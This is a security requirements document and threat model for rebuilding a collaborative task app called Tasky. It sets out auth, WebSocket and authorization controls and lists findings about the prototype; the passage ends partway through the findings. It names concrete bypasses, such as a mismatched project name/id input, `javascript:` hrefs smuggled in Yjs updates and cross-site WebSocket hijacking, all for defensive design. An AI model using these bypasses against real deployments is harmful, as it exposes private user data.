# Tasky v2: Security Requirements

Status: requirements for the v2 rebuild (fresh codebase; the prototype in `src/` is the behavioural spec only). Written 2026-11-30.
Stack: one Node process (Next.js App Router + custom `server.ts` + Hocuspocus on `/api/collab`), PostgreSQL/Drizzle, Better Auth (Google only, DB sessions), Yjs/TipTap for notes and task descriptions, live `{type,id}` invalidation events over SSE (`/api/events`), a private S3-compatible bucket, and in-process jobs.

Line references point at the prototype. Abbreviations: `P` = `src/model/permissions.js`, `TM` = `src/model/TaskyModel.js`, `TMB` = `src/model/TaskyModelBase.js`, `WS` = `src/demo/workspaces.js`. Every reference below was re-checked against `src/` on 2026-11-30. Library claims cite official docs. Anything I could not confirm is marked **Unverified:**.

---

## 1. Summary

The prototype's permission rules are careful, but they all run in the browser over a state blob that holds the whole workspace. `P` and the guards in `TM.setState` (`TM:785-1136`) are a good written spec for the server policy. None of them is a security boundary.

v2 adds two attack surfaces that the old design did not have. The first is a long-lived WebSocket that carries binary Yjs updates and presence. The second is a push channel. Both must run the same policy as the HTTP API, and both must react when access is revoked.

Principles:
1. **The server decides.** Identity comes from the Better Auth session. Role comes from our `memberships` row. Access comes from one policy module, checked on every HTTP request, on every WebSocket document open, and inside every job.
2. **Send only what the reader may see.** No endpoint returns the whole workspace. Invalidation events carry ids only, and they go only to users who can read the item.
3. **Fail closed.** A missing membership, an inactive membership or an unknown role gets 403 or a closed socket. A role is never defaulted.
4. **The server owns history.** Authors, timestamps, trash owners, notifications, activity, roles and derived HTML are never taken from the client.
5. **Ids, not names.** Access checks key on `project_id` and `user_id`, never on display names or project names.

### Top risks

| # | Sev | Risk | Section |
|---|---|---|---|
| F1 | High | Full-state model: every member sees everyone's personal notes, inbox and timers | §7 |
| F2 | High | Guests receive every member's email and the full team list | §7 |
| F3 | High | Role resolution fails open (`"owner"` / `"member"` defaults) | §7 |
| F4 | High | Comment edit/delete authorship is checked only in the UI | §7 |
| F5 | High | *New:* a Hocuspocus document name is client-chosen. Without a per-document check, any signed-in user can sync any note or description | §6, §7 |
| F6 | High | *New:* revocation (removal, demotion, unshare, trash) does not reach open WebSockets unless we build it | §6, §7 |
| F7–F16 | Medium | Personal-note trash shared; trash owner by name; Trash "Delete all"; notifications to non-readers; project lookup by name; others' drafts; managers editing managers; read-only/awareness on collab docs; stored XSS via Yjs-derived HTML; DoS via huge docs | §7 |
| F17–F24 | Low | CSV formula injection; "Convert to parent task" unchecked; inline data-URL images and remote image tracking; API tokens; sprint stats/days-off overshare; demo and creator list in client code; invalidation metadata; guests deleting tasks | §7 |

---

## 2. Threat model

### 2.1 Actors

| Actor | Has | Wants / can try |
|---|---|---|
| **Outsider** | Internet access, a Google account | Sign in without an invite, phish the Google flow, cross-site WebSocket hijacking (CSWSH) from a page the victim visits, CSRF, DoS on `/api/collab`, scanning a public preview |
| **Guest** (client, intern, part-timer) | A session and access to shared projects only (`P:131-136`) | Read other clients' projects and the team's emails, escalate role, open doc names it was never given, edit outside shared projects, spoof presence |
| **Member** | All projects not taken off (`P:131-136`) | Read others' personal notes, inbox and drafts, edit or delete others' comments and time, purge others' trash, connect read-write where only reading is allowed |
| **Manager** | Team and share management (`P:73-85`) | Demote or remove other managers (`TMB:9671-9687`), bulk-purge trash, bulk export, reach projects they were taken off |
| **Owner** | Everything | Main risk is account takeover. Deleting the workspace and transferring ownership need the link name typed back and a sign-in in the last 10 minutes (`server/workspaces.ts`; D6) |
| **Ex-member** | A session cookie, an open WebSocket, API tokens, an exported CSV, a bookmarked note link | Keep reading or typing after removal or demotion |
| **Malicious tab** | Script in a page or tab the victim has open (XSS in Tasky, or a cross-site page) | XSS through rich text or Yjs content, then ride the session over HTTP and WebSocket; CSWSH; push oversized or malformed Yjs updates; spoof awareness |

### 2.2 Assets

| Asset | Sensitivity |
|---|---|
| Google identity and Better Auth session | High (account takeover) |
| Client project data: tasks, descriptions (Y.Doc), comments, attachments, project notes | High (confidentiality between clients) |
| Personal notes (Y.Doc), personal-note trash, drafts, inbox | High (private by design) |
| Time entries, timesheets, time report, manager estimates, HRMS days off | Medium-high (HR) |
| Team list: emails, roles, departments | Medium |
| API tokens | High (they act as the user) |
| Exports (CSV) | High (bulk exfiltration) |
| Audit log, task activity | Medium (integrity) |
| Service availability: one process serves everything | Medium (one bad doc can stall everyone) |

### 2.3 Trust boundaries

| # | Boundary | Crosses it | Control |
|---|---|---|---|
| B1 | Browser → HTTP API / route handlers / Server Actions | JSON mutations, uploads | Session, Origin check, zod, policy |
| B2 | Browser → `/api/collab` **WebSocket upgrade** | Cookie and Origin headers | Origin allowlist and session check **before** the upgrade completes |
| B3 | WebSocket → **per-document** open (`onAuthenticate`) | A client-chosen `documentName` | Strict name parse, then a policy read/write decision per document |
| B4 | WebSocket → **Yjs update stream** | Binary CRDT updates and awareness | Read-only rejection, size and rate limits, never trusting content |
| B5 | Y.Doc → derived HTML/plain text | Server-generated HTML | Schema render, then `sanitize-html` with the prototype allowlist |
| B6 | Server → client push (invalidation) | `{type,id}` | Recipient filter through the policy |
| B7 | Server ↔ Google OAuth | Code, ID token | Better Auth state/PKCE, `email_verified`, invite gate |
| B8 | Server ↔ bucket | Object keys | Private bucket, server-authorised download |
| B9 | Jobs → DB | System actor | Same policy for anything user-visible (notifications) |
| B10 | Public API (Bearer `tsk_`) | Token | Hash lookup, scope, expiry, live role |

---

## 3. Tenant and workspace isolation

**The prototype supports multiple workspaces.**
- `WS:66-76` lists the built-in workspace plus any created through onboarding.
- `WS:116` returns the workspaces a person belongs to.
- `WS:118-119` gates creation on `APPROVED_CREATORS` (`WS:22`).
- `WS:196` creates a workspace. There is a `/create-workspace` route and a Settings → Workspaces tab (`routes.js:312`).
- `WorkspaceSwitcher.jsx:14-23` shows a switcher when the user belongs to more than one workspace.

Requirements:
- Put `workspace_id` on every tenant row. Every query helper takes `(workspaceId, actor)` as required arguments. Postgres row-level security is not required; the policy module is the control (§8.1).
- Resolve the slug to an id once per request, then load the caller's membership **in that workspace**. A session is per user; roles are per workspace.
- Keep the slug rules from `WS:177-193` (length, reserved slugs, no `tasky` prefix) on the server. The slug is not a secret.
- **Collab document names** contain the workspace: `ws:{workspaceId}:note:{id}` and `ws:{workspaceId}:task:{id}`. The server parses the name, loads the row, and checks that `row.workspace_id` matches the name and that the caller is a member there. A name that fails any step closes the connection.
- **Invalidation recipients** are computed per workspace. A socket subscribes to one workspace at a time, chosen by the server from the membership it checked.
- **Membership today matches by uid OR case-insensitive email** (`WS:81, 111`). In v2, bind an invite row (email) to the Better Auth user id on first sign-in, then match by user id only. Normalise emails (trim, lowercase) and make them unique per workspace.
- Move `APPROVED_CREATORS` out of client code into an env var or table (finding F22).
- Owner protection: the owner is not on the team list and cannot be removed, demoted or taken off a project (`WS:93-97`, `TM:842-855`). Keep it.

---

## 4. Authentication with Better Auth

### 4.1 Google provider and the invite-only gate
- **Prototype rule** (`WS:129-141`): after sign-in a person goes to the workspace they used last. If they have none and are an approved creator, they go to `/create-workspace`. Everyone else goes to `/no-access`. That page offers "Sign in with a different account" (`app/no-access/page.jsx`).
- **v2:** a Google account that is not invited to any workspace, does not own one and is not an approved creator gets **no user row and no session**. Redirect it to `/no-access`.
  - Better Auth documents `user.validateUserInfo` to "reject an OAuth identity before Better Auth creates a user", plus provider options `disableSignUp` and `disableImplicitSignUp` ([OAuth concepts](https://www.better-auth.com/docs/concepts/oauth)).
  - Put the invite check in `validateUserInfo`.
  - **Unverified:** the exact hook signature in the installed version. Pin the version and write an integration test.
- **A returning user who has since been removed** still has a user row. Better Auth's `validateUserInfo` also runs on sign-in for existing users (`source.action: "sign-in"`, 1.7.29), so the same invite check blocks a removed user from getting a new session. Test it.
- **Scopes** are `openid email profile` only. Use separate OAuth clients for production and preview, each with exact redirect URIs (`https://<domain>/api/auth/callback/google`, per the [Google provider docs](https://www.better-auth.com/docs/authentication/google)).
- **Staff domain (optional):** Better Auth's Google `hd` option rejects tokens without the matching hosted-domain claim ([Google docs](https://www.better-auth.com/docs/authentication/google)). Guests use personal Gmail, so `hd` can't be global. If wanted, enforce it per role in our own gate (decision D8).

### 4.2 `email_verified`
- Accept a Google identity only when the ID token says `email_verified = true`. The email is used **only** to match the invite row the first time.
- Better Auth's `requireEmailVerification` defaults to `false` ([OAuth concepts](https://www.better-auth.com/docs/concepts/oauth)).
- **Unverified:** whether the Google provider maps `email_verified` into `user.emailVerified` in every version. Check it ourselves in `validateUserInfo` and `mapProfileToUser` instead of relying on the default.
- Keep `overrideUserInfoOnSignIn` at its default `false`. A later Google profile change must not rewrite the email used for membership.

### 4.3 Cookies and session lifetime
| Item | Better Auth default (cited) | v2 requirement |
|---|---|---|
| `HttpOnly` | On by default ([security](https://www.better-auth.com/docs/reference/security)) | Keep |
| `Secure` | On when the base URL is `https` (same) | Production base URL must be `https`. Test that the cookie has `Secure` |
| `SameSite` | `Lax` (same) | Keep `Lax` (`Strict` breaks the OAuth return) |
| Cookie name/prefix | **Unverified:** `better-auth.session_token`, with a `__Secure-` prefix on https | Assert in a test |
| Session `expiresIn` | 7 days ([session management](https://www.better-auth.com/docs/concepts/session-management)) | Keep 7 days sliding (decision D9 if longer is wanted) |
| `updateAge` | **Unverified:** 1 day (the docs only show 1 day as an example) | Set it explicitly to 1 day |
| `freshAge` | 1 day (same) | Use a fresh-session check (≤10 min) before creating an API token, as the prototype UI promises (`ApiTokensSection.jsx:51, 125`) |
| `cookieCache` | Off unless configured. The docs warn revoked sessions stay valid until the cache `maxAge` (same) | **Keep it off.** Revocation must be immediate |

### 4.4 Revocation on removal and demotion
- Sessions are DB rows. **Removal** deletes the user's session rows for good. Better Auth exposes client `revokeSessions()` ([session management](https://www.better-auth.com/docs/concepts/session-management)); from our server, delete by `user_id` with Drizzle inside the removal transaction.
- **Demotion** (manager → member, any → guest) keeps the session, because the role is re-read on every request. It does, however:
  - revoke API tokens when demoted to guest
  - reset share lists (`accessResetUids`/`clearProjectAccess`, `P:342-394`, `TM:856-865`)
  - **force-close the user's WebSockets** (§6.1)
- If a user belongs to several workspaces, removal from one must not delete sessions used for the others. In that case only close the sockets for that workspace and revoke that workspace's tokens.

### 4.5 CSRF and Origin checks
- **Better Auth's own routes** check the `Origin` header against `trustedOrigins` and trust only the base URL by default. They prefer non-simple (JSON) requests for state changes and use OAuth state and PKCE ([security](https://www.better-auth.com/docs/reference/security)). Keep `trustedOrigins` at exactly the production origin.
- **Our own route handlers are not covered by Better Auth.** Every state-changing request must:
  - be POST, PUT, PATCH or DELETE (never a GET with side effects)
  - send `Content-Type: application/json`
  - carry an `Origin` that exactly matches the app origin (reject missing or `null`)

  Do this in one wrapper used by every mutation. Server Actions, if used, check Origin against Host themselves. **Unverified** for the Next 16 custom-server setup; test it.
- **The WebSocket upgrade needs its own Origin check.** `SameSite` is about *sites*, not origins: a sibling subdomain or another app on the same registrable domain is same-site and gets `Lax` cookies. Browser handling of SameSite on WebSocket handshakes has also varied. A cross-site page that opens `wss://tasky/api/collab` is CSWSH.

  In `server.ts`, on `upgrade` for `/api/collab`:
  1. Reject unless `Origin` is exactly the app origin. Write a 403 and destroy the socket.
  2. Validate the session from the cookie (`auth.api.getSession({ headers })`) and reject if there is none.
  3. Only then hand off to Hocuspocus. Pass the user id through the connection context, not through the token.
- The public API uses Bearer tokens only, never cookies, and sends no `Access-Control-Allow-Credentials`.

### 4.6 Rate limiting
- Better Auth's built-in limiter is on in production only, at 100 requests per 10 s, with in-memory storage. It reads the IP from `X-Forwarded-For` by default, which clients can spoof ([rate limit](https://www.better-auth.com/docs/concepts/rate-limit)).
- `ipAddressHeaders` and `trustedProxies` match the host's proxy (Cloudflare, then ours; `server/auth.ts`): the visitor is the last address that isn't Cloudflare's, whatever they put in the header themselves.
- In-memory storage is fine for one process.
- Our own endpoints need their own limits (§6.3, §8).

---

## 5. Authorization matrix

Legend: O owner, Mg manager, Me member, G guest. "proj" = only where `canAccessProject` holds (`P:131-136`: owner always; guest if shared via project/folder/space; member/manager unless taken off; and status `active`, `P:143-144`). "own" = only the actor's rows. "—" = denied. **decide** = the prototype is ambiguous or the behaviour is questionable; implement the prototype's behaviour until the owner decides (§9).

The task's project is resolved **by `project_id` only** (F11). Comments, reactions, activity, attachments, links, followers and the description document inherit the task's visibility.

| Resource × action | O | Mg | Me | G | Evidence |
|---|---|---|---|---|---|
| Enter workspace | ✓ | ✓ | ✓ | ✓ | must be the owner or on the team list, `WS:88-113` |
| Create workspace | approved creator | ← | ← | ← | `WS:22, 118-119` |
| Settings: company, billable default | ✓ | — | — | — | `P:76-77` |
| Settings: tasks, departments, work schedule, sprint rules | ✓ | ✓ | — | — | `P:78-79`, `routes.js:309` |
| Settings: teams and their photos (upload, change, remove); everyone in the workspace sees the photos | ✓ | ✓ | — | — | `canEditSetting`, `canFile` |
| Settings: team list (invite, role, remove) | ✓ | ✓ (**decide** for manager rows, F13) | — | — | `P:74-75`, `TMB:9671-9687` |
| Workspace: delete (soft, 30 days), transfer ownership | ✓ (typed link name + re-auth) | — | — | — | new: `server/workspaces.ts`. Transfer goes to an active manager or member; the former owner becomes a manager |
| Workspace: restore a deleted one | ✓ (its recorded owner, within 30 days) | — | — | — | account-scoped; others get 404 |
| Settings: profile, notifications, preferences | own | own | own | own | `TM:816-837` |
| Imports / exports | ✓ | ✓ | — | — | `TM:822-826`, `routes.js:309` |
| API tokens: create, list, revoke | own | own | own | — | `integrations.js:360`, `routes.js:311` |
| Team page, time report | ✓ | ✓ | — | — | `routes.js:300-301` (team route), `TM:1128-1130` |
| Members directory | all + emails | all + emails | all + emails | people sharing a project, **no emails** | `TMB:8890-8921` (UI only, F2) |
| Spaces/folders: create, rename, delete, statuses | ✓ | ✓ (not where taken off) | — | — | `P:444-460` |
| Project: AI workflow, read and save (`workflow.save`; session only, no API tokens; others get 403 on save, 404 on read) | ✓ | proj | — | — | `server/workflow.ts` |
| AI run: read its state, result, files, error (code and message) and pending request | proj | proj | proj | proj | `canRun`; by the task's current project, 404 otherwise. Session only, no API tokens |
| AI run: until when it waits, and the runner's state | ✓ | proj | proj | — | When the Claude usage limit resets is not for guests: `loadTasks` (every answer that carries tasks) and `loadRun` leave the time out, and their snapshot has no runner. They still see why it waits |
| AI run: read its events, usage, model, instruction and Claude app link | proj | proj | proj | — | `canRun`; guests get 404 on the events, and the run without the other fields. The instruction is left out for everyone once the task is in another project than the run started in |
| AI run: start by putting a task in an AI stage | proj | proj | proj | proj, but it waits for a member's approval | `server/runState.ts`. Also waits when the stage needs approval first. Nothing starts without `RUNNER_TOKEN_HASH` |
| AI run: start, retry, cancel, approve, ask for changes, answer (`run.start`, `run.cancel`, `run.decide`) | proj | proj | proj | — | `canRun`, by the task's current project, with the role and access read once everything the change needs is locked. A guest of the project gets 403; whoever can't open it gets 404, the same as for an id that doesn't exist. Session only |
| AI run: cancel by moving or deleting its task | proj | proj | proj | proj | follows "edit task"; changing the workflow or the places cancels too |
| Space/folder/project share lists | ✓ | ✓ except managers and owner | — | — | `TM:842-855`, `P:402-436` |
| Project: create, rename, move, delete | ✓ | proj | — | — | `TM:842-855` |
| Project: view | ✓ | proj | proj | proj | `P:131-136` |
| Task: view | proj | proj | proj | proj | `P:172-222` |
| Task: create | proj | proj | proj | proj (needs ≥1 shared project) | `TM:2782` |
| Task: edit fields, status, sprint, parent | proj | proj | proj | proj | `TM:872-913` |
| Task: assign / set PM | proj; assignee must be an active project member | ← | ← | ← | `TM:891-910` |
| Task: move project | needs both projects; inaccessible assignee/PM → mover | ← | ← | ← | `TM:883-899` |
| Task: convert to subtask | proj + depth limit | ← | ← | ← | `TM:570-596, 2083-2086, 922-934` |
| Task: convert to parent task | proj (**unchecked in action**, F18) | ← | ← | ← | `TMB:4665-4671` |
| Task: delete to trash | proj | proj | proj | proj (**decide**, F24) | `TM:346-353` |
| **Task description doc: connect read-write** | proj | proj | proj | proj | follows "edit task", `TM:872-882` |
| **Task description doc: connect read-only** | none in the prototype. `readOnly` is computed (`TM:2028`) but scoped views never contain such tasks (`P:172-222`). **decide** whether any read-only case exists | | | | |
| Drafts (`draft: true`) | own only | ← | ← | ← | not enforced, `P:204-216` (F12) |
| Comment: read, create, reply | proj | proj | proj | proj | `TM:1018-1030` |
| Comment: edit | own | own | own | own | UI only, `TMB:666-670` (F4) |
| Comment: delete | own or any (proj) | own or any (proj) | own | own | UI only, `TMB:672, 725-727` (F4) |
| Reactions | own, proj | ← | ← | ← | `TM:1031-1050` |
| Attachments, links: add | proj | proj | proj | proj | |
| Attachments: remove | **decide** (today anyone who can edit the task) | | | | `attachments.js` (no check) |
| Time entries: create/edit/delete | own | own | own | own | `TM:1050-1062` (no role may change another person's entries) |
| Followers: self | proj | ← | ← | ← | `TM:1079-1120` |
| Followers: add others | target must have access | ← | ← | ← | `TM:1079-1120` |
| Project note: read, create, edit | proj | proj | proj | proj | `projectNotes.js:67-69` |
| Project note: delete | proj | proj | own | own | `projectNotes.js:61-62` |
| **Project note doc: connect read-write** | proj | proj | proj | proj | same as edit |
| Personal note: CRUD | own | own | own | own | `accountStates[uid].pnotes` |
| **Personal note doc: connect read-write** | owner of the note only | ← | ← | ← | the note belongs to one user |
| **Personal note: read via shared link** | anyone in the workspace if `sharedWithWorkspace` (**decide** for guests, D3). **No socket:** readers get the server-derived HTML over HTTP and refetch on invalidation (architecture.md §7.4) | ← | ← | ← | `TaskyDemo.jsx:255-271`; rendered read-only `SharedNoteDialog.jsx:55`; shared by "Copy link" `TMB:6241-6290` |
| Personal-note trash | own | own | own | own | `TM:605-611` (data not filtered, F7) |
| Trash (tasks, project notes): list | all | not hidden projects | proj | proj | `P:271-277` |
| Trash: restore, purge, "Delete all" | any | any visible | own deletions | own deletions | `TM:605-611, 1646-1678` (F8, F9) |
| Sprints: read | ✓ | ✓ | ✓ | ✓ | `P:266-270` |
| Sprints: create, edit, start, complete | ✓ | ✓ | — | — | `sprints.js:830` |
| Sprint overview (stats) | ✓ | — | — | — | `sprints.js:661` (UI only, F21) |
| Inbox: read, mark | own | own | own | own | `P:241-244` |
| Notification: create (server) | recipient active **and** can open the item | | | | missing, `TM:1231-1235` (F10) |
| Search, workload | scoped like tasks | ← | ← | ← | |
| HRMS days off | ✓ | ✓ | **decide** | **decide** | `sprints.js:344` |
| Public API (`tsk_`) | the token owner's live role and access | ← | ← | no tokens | `integrations.js:360` |

Server-owned fields the client never writes (already stripped at `TM:811-813, 816-837`): activity, created-by, notifications, trash owner, `deletedBy`, comment and log authors, `createdAt`, `doneStats`, token records, import history, roles and status, `projectId` derivation, **and the derived HTML/plain text of every Y.Doc**.

---

## 6. Real-time controls

### 6.1 WebSocket authentication and revocation
1. **Upgrade** (`server.ts`): exact Origin match, then session lookup (§4.5). Store `{userId, sessionId}` on the connection context. Reject everything else before Hocuspocus sees it.
2. **`onAuthenticate`, per document.** Hocuspocus calls it with `documentName`, `requestHeaders` and `connection.readOnly`. Throwing terminates the connection ([hooks](https://tiptap.dev/docs/hocuspocus/server/hooks)). In it:
   - Parse `documentName` strictly: `^ws:[a-z0-9]{10}:(note|task):[a-z0-9]{10}$` (10-char base36 ids; personal and project notes share the `note` type, architecture.md §7.2).
   - Load the row and membership, and run `policy.docAccess(actor, doc)`. The result is `"write" | "read" | "none"`.
   - `none` → throw. `read` → set `connection.readOnly = true`.
   - Trashed or deleted items → `none`.
   - Ignore the `token` (it is an empty string when not sent, per the same page).
   - Hocuspocus also caps pre-auth abuse: `maxPendingDocuments` 100, `maxUnauthenticatedQueueSize` 5 MiB, `maxUnauthenticatedQueueMessages` 1000, and `timeout` 60 s acts as the pre-auth deadline ([configuration](https://tiptap.dev/docs/hocuspocus/server/configuration)). Lower `maxPendingDocuments` to about 20.
3. **Connection registry.** Keep `Map<userId, Set<{connection, documentName, workspaceId}>>`, filled in `onConnect` and emptied on disconnect. This lets us close exactly one user's sockets.
4. **Forced disconnect.** In the same request that commits the change, after commit, close the affected sockets for each of these events:

   | Event | Sockets closed |
   |---|---|
   | Removal | all of the user's sockets in that workspace |
   | Demotion | all of the user's sockets in that workspace; they reconnect and are re-authorised |
   | Project, folder or space unshare / take-off | the user's sockets for docs in the affected projects |
   | Task or note trashed or purged | everyone's sockets on that doc (note unshare needs no close: shared-link readers hold no socket, §5) |
   | Sign-out | that session's sockets |

   `closeConnections(documentName?)` exists in 4.9.0. Our own registry is still needed to close one user's sockets.
5. **Periodic re-check.** A socket can outlive its session (7-day expiry). Every 5 minutes, and on any received message after the interval, re-check that the session exists and the policy still allows access. If not, close with a 4401/4403-style code. This is the safety net for any revocation path we forget.

### 6.2 Server-side read-only enforcement
- Setting `connection.readOnly = true` means "changes will not be accepted and synced to other clients" ([hooks](https://tiptap.dev/docs/hocuspocus/server/hooks)). 4.9.0 refuses both sync step 2 and update on read-only connections (`MessageReceiver.ts`).
- So add a belt-and-braces check in `beforeHandleMessage`: if our registry says this socket is read-only for `documentName` and the message is a sync update, throw (closes the socket). Throwing there closes the connection (same page).
- Add a test where a read-only client sends an update and the persisted state is unchanged.
- The client-side TipTap `editable: false` is UX only.

### 6.3 Size and rate limits
The `ws` library's default `maxPayload` is 100 MiB ([ws docs](https://github.com/websockets/ws/blob/master/doc/ws.md)), and Hocuspocus passes no limit of its own ([configuration](https://tiptap.dev/docs/hocuspocus/server/configuration)). The defaults are therefore unsafe for a single shared process.

| Limit | Value (start here, tune later) | Where |
|---|---|---|
| Max WebSocket message | 1 MiB (`maxPayload` in the crossws adapter's `serverOptions`, architecture.md §2.2) | `server.ts` |
| Max encoded doc state | 2 MiB per note or description (see F19: images leave the doc) | `onChange`/`onStoreDocument`: if `Y.encodeStateAsUpdate(doc).length` exceeds it, close the editing socket and refuse to persist that state |
| Update rate per socket | *Optional for a 30-person internal tool:* ~60 messages/s burst, 20/s sustained (token bucket) | `beforeHandleMessage` |
| Open docs / sockets per user | *Optional:* 20 docs, 10 sockets | registry / upgrade handler |
| Awareness payload | 2 KiB per state | `beforeHandleMessage` (**Unverified:** that awareness messages pass through it) |
| Pre-auth | as in §6.1 | Hocuspocus config |

### 6.4 Awareness and presence leakage
- Hocuspocus relays awareness (name, colour, cursor, selection) to everyone on the same document. Only people authorised for that doc can join, so presence leaks no more than the doc. **That holds only if §6.1 is right.**
- **Shared personal notes (read-only readers).** The prototype shows a shared note as static read-only text (`SharedNoteDialog.jsx:55`), with no presence at all. Architecture §7.4 gives these readers **no socket**, so no awareness flows in either direction. If D3 ever wants presence for readers, they would need a read-only socket, and §6.2 then applies.
- **Awareness is client-authored.** A user can claim another user's name or colour. Render cursor labels from the server-known user id, not from the client's free text, by having the server tag each socket's awareness with its `userId`. **Unverified:** whether Hocuspocus lets the server rewrite awareness. The fallback is to accept the risk (internal users) and cap the size.
- Put nothing in awareness except `{userId, name, colour, cursor}`. No emails, which keeps guests from seeing emails (F2).

### 6.5 Invalidation events
- Payload is `{type, id}` only. No titles, no diffs, no project names. Clients refetch through the authorised API.
- **Recipients are computed after commit** with the policy:
  - For updates: users who can read the item **now**.
  - For moves, unshares and deletes: also users who could read it **before**, so their lists drop it.

  A user who was never able to read the item never learns its id.
- Access changes (share edits, role changes) send that user one `{type:"access"}` event, which triggers a full refetch.
- Events are delivered over an authenticated **SSE** stream, `GET /api/events` ([architecture.md §6](architecture.md#6-live-updates-sse)). The session is checked when the stream opens (an `Origin` header, if sent, must match; same-origin `EventSource` GETs normally send none), and the server closes it when the session is revoked or the user loses workspace access. The stream is server→client only and accepts no client payload.
- **Jobs** (repeating tasks, trash purge, sprint rollover) emit events through the same recipient function.

### 6.6 Deriving and sanitising HTML from a Y.Doc
- The derived HTML and plain-text copy (for previews, search, export, notifications and API) is **produced only by the server**:
  1. Read the doc's `Y.XmlFragment`.
  2. Convert it to a ProseMirror doc with the **same TipTap schema** as the editor. Unknown node and mark types are dropped by the schema.
  3. Serialise to HTML.
  4. Pass the result through `sanitize-html` with the prototype allowlist (`richText.js:25-122`): `safeUrl` (`richText.js:3-10`), the image rule, and `data-mention-uid` restricted to `[\w-]{1,128}` (`richText.js:108-111`).
- Never accept derived HTML from the client.
- A malicious writer can craft a raw Yjs update that bypasses the editor UI (a `javascript:` link href, odd attributes). The schema and the sanitiser are the defence. Every place outside the editor renders only the sanitised copy, through the `RichText` equivalent (`RichText.jsx:11` uses `dangerouslySetInnerHTML`).
- **Inside the editor**, TipTap's Link extension must use a protocol allowlist (http, https, mailto). **Unverified:** the default `isAllowedUri` behaviour of the pinned TipTap version. Set it explicitly.

### 6.7 Mention notifications
- The prototype notifies mentions **only from comments** (`TM:1406-1412`, calling `mentionedPeople`). Descriptions and notes never notify. Do not add description or note mention notifications (no new features).
- On comment save the server:
  1. Finds the mentioned people exactly as the prototype does (`mentionedPeople`, `lib/mentions.js:25-50`): `data-mention-uid` chips in the sanitised HTML **and** a typed `@Firstname` matching any word of a person's name.
  2. Keeps only users who are active **and** pass `canAccessProject` for the task's project. The picker already does this in the UI (`TM:2633-2635, 2765-2769`).
  3. Then creates the notifications.
- Re-check on inbox read.

### 6.8 DoS via huge docs
- One process serves HTTP and every doc. A 50 MB Y.Doc loaded, merged and re-encoded on every debounce would stall the event loop for everyone.
- Controls:
  - the limits in §6.3
  - images stored in the bucket, not inline (F19)
  - `debounce`/`maxDebounce` left at the defaults of 2 s and 10 s
  - unload docs when no connections remain (the Hocuspocus default behaviour)
  - a job that logs any doc whose state exceeds 1 MiB
  - compaction: save `encodeStateAsUpdate` rather than appending raw updates
- Reject an over-limit doc on load by refusing the connection, not by crashing.

---

## 7. Findings

Severity assumes the prototype's behaviour carried into v2 as is. Each finding gives evidence, the failure and the fix.

**F1 High: the full state reaches every client.**
- Evidence: `needsScope` is false for owners, and for members and managers not taken off anything (`P:151-159`), so `cur()` returns the untrimmed state (`TM:223-227`). Even when scoped, `scopeStateToGuest` spreads `...e` (`P:223-224`) and managers keep all `accountStates` (`P:249-252`): personal notes, inbox, timers, filters.
- Failure: a member opens devtools and reads everyone's personal notes.
- Fix: no state-blob endpoint. Use resource endpoints that run the policy. `collectStatePaths` (`P:512-654`) is a useful map of per-user collections.

**F2 High: guest email and team-list leak.**
- Evidence: `scopeStateToGuest` keeps `directory` and `set.members` through `...e` (`P:223-224`). Only the view model filters people and replaces emails with "Teammate" (`TMB:8890-8921`).
- Failure: a client (guest) gets every staff email and role.
- Fix: a guest serialiser for members, mention pickers, assignees and awareness. It returns only people sharing a project, with name and avatar and no email.

**F3 High: role resolution fails open.**
- Evidence: `var ce = i.role || n.viewRole || "owner"` (`TMB:316`). `cur()` falls back to `props.session.role` (`TM:223`). An unknown uid becomes `role: "member"` (`TM:677-684`).
- Failure: a missing or blank role grants owner. A removed user becomes a member.
- Fix: the role comes from the membership row on every request and on every WebSocket open. No row or an inactive row gets 403 or a closed socket. The policy module has no default role.

**F4 High: comment authorship is enforced only in the UI.**
- Evidence: `canEdit = (ao.who || a) === a`, so a comment with no author counts as yours (`TMB:666`). `canDel` (`TMB:672`). The `setState` guard checks only that the task is visible (`TM:1018-1030`).
- Failure: a crafted request edits or deletes a colleague's comment.
- Fix: edit only when `author_id = me`. Delete when author, or manager/owner with project access. Never accept the author from the client.

**F5 High (new): any document name can be opened.**
- Evidence: in v2 the Hocuspocus document name comes from the client. In the prototype a shared note is looked up by `?owner=` and note id and then checked for `sharedWithWorkspace` client-side (`TaskyDemo.jsx:255-271`).
- Failure: without §6.1, any signed-in user, or a cross-site page using the victim's cookie, opens `ws:…:note:<id>` and syncs someone's private note, read-write.
- Fix: §4.5 upgrade checks, §6.1 per-document policy, and the read-only rules in §5. Add tests per persona × doc type.

**F6 High (new): revocation does not reach live connections.**
- Evidence: the prototype applies role changes "on their next page load" (`WS:84-86`). WebSockets have no page load.
- Failure: a removed guest keeps typing in a client's task description for as long as the tab stays open.
- Fix: the §6.1 registry, forced close in the same request, a periodic re-check, and deleting session rows (§4.4) with `cookieCache` off.

**F7 Medium: personal-note trash is shared.**
- Evidence: `trash` keeps every `type === "note"` entry for every role (`P:271-273`). Only the UI filters it (`AppRoot.jsx:147`).
- Fix: store personal-note trash per user (the intended path is `users/{uid}/noteTrash`, `P:617-618`). Never serve it to anyone else.

**F8 Medium: trash ownership falls back to the display name.**
- Evidence: `t.owner ? t.owner === me : t.deletedBy === this.getProfile().name` (`TM:606`). Names are user-editable.
- Fix: store `deleted_by_user_id` only.

**F9 Medium: Trash "Delete all" is shown to every role.**
- Evidence: the button renders whenever the list is non-empty, for every role (`TrashSection.jsx:44-51`). The model limits it to entries `canManageTrash` allows (`TM:1646-1678`), so for members it means "all mine", while for managers it means everyone's deleted tasks, irreversibly.
- Failure: a server endpoint named `DELETE /trash` that purges literally all rows. A manager wiping colleagues' deletions with no trail.
- Fix: the endpoint takes explicit ids and re-filters by policy. Purge runs in a transaction, is audited and closes sockets on the purged docs. Whether managers may bulk-purge others' items is **decide** (D2).

**F10 Medium: notifications reach people who cannot see the item.**
- Evidence: the notify helper checks only that the recipient is active and opted in (`TM:1231-1235`). Mentions come from `data-mention-uid` chips (`richText.js:108-111`) and from typed `@Firstname` text (`lib/mentions.js:25-50`), which matches any active person with that name (feature-inventory decision 16). The notification text holds the task name and a 140-character excerpt (`TM:1238`).
- Fix: §6.7. Check access on create and again on read.

**F11 Medium: projects are resolved by name before id.**
- Evidence: `projectOfTask` finds by `t.project` name, then by `projectId` (`P:139-141`). Access checks rely on it (`TM:879`, `TM:350`).
- Failure: `{project:"Allowed", projectId:"hidden"}` passes the check.
- Fix: `project_id` only. Reject a client-sent project name.

**F12 Medium: other people's draft tasks are visible.**
- Evidence: `draft: true` tasks pass the scope filter for every viewer (`P:204-216`).
- Fix: drafts belong to their author, or stay client-only.

**F13 Medium: managers can change other managers.**
